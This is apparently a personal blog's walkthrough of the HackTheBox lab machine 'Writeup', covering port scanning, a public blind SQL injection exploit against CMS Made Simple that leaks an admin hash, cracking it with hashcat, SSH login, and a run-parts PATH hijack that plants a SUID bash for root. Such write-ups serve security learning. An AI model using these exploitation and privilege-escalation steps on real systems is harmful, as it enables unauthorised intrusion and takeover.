---
title: "Hackthebox Writeup Walkthrough"
description: "Hackthebox Writeup Walkthrough"
date: 2026-11-14 18:22:40 +0530
categories: [Walkthrough]
tags: [hackthebox,Writeup,Walkthrough,Linux]
image :
    path : /assets/img/writeup/banner.png
---

- Writeup is a Linux Easy Level Machine . a CMS Made Simple install is vulnerable to a blind SQL injection that leaks the admin hash and salt , i crack it to log in over SSH , then notice that root runs `run-parts` from a world-writable PATH directory whenever someone logs in , which i hijack to get a root shell .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH and Apache , and robots.txt points at a `/writeup/` directory .

```
$ nmap -sC -sV -p- 10.129.200.81 --min-rate=5000 -oN writeup.nmap

22/tcp open  ssh     OpenSSH 9.2p1 Debian
80/tcp open  http    Apache 2.4.25 ( robots.txt → /writeup/ )
```

![](/assets/img/writeup/20251011091733.png)

- the `/writeup/` page is built with CMS Made Simple . that version is vulnerable to CVE-2019-9053 , a time-based blind SQLi in the News module .

![](/assets/img/writeup/20251011091842.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i run the public exploit , which confirms the injection and dumps the admin username , salt and password hash .

```
$ python3 exploit.py -u http://writeup.htb/writeup -c -w password.txt
[+] Salt for password found: 5a599ef579066807
[+] Username found: jkr
[+] Password found: 62def4866937f08cc13bab43bb14e6f7
```

- the hash is `md5($salt.$pass)` , so i feed it to hashcat mode 20 as `hash:salt` and it cracks instantly .

```
$ hashcat -a 0 -m 20 hash.txt /usr/share/wordlists/rockyou.txt
62def4866937f08cc13bab43bb14e6f7:5a599ef579066807:raykayjay9
```

- those creds reuse on SSH , giving me a shell as jkr and user.txt .

```
$ ssh jkr@10.129.200.81
jkr@writeup:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- there is no sudo , so i run pspy to watch what root does . every time a user logs in , root runs a chain that calls `run-parts` with a PATH that puts `/usr/local/sbin` and `/usr/local/bin` first .

```
$ ./pspy64
UID=0 ... sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:... run-parts --lsbsysinit /etc/update-motd.d ...
```

- both of those directories are writable by my group , so i drop a malicious `run-parts` there that copies bash to a SUID binary , then SSH in again to trigger it .

```
jkr@writeup:~$ echo -e '#!/bin/bash\ncp /bin/bash /bin/arch\nchmod u+s /bin/arch' > /usr/local/bin/run-parts
jkr@writeup:~$ chmod +x /usr/local/bin/run-parts
```

- after the next login the SUID bash is in place , and i drop into a root shell to read root.txt .

```
jkr@writeup:~$ /bin/arch -p
arch-5.0# cat /root/root.txt
```

- Writeup done . a blind SQLi in CMS Made Simple leaking the admin hash , a quick hashcat crack for SSH access , and a `run-parts` PATH hijack on login for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
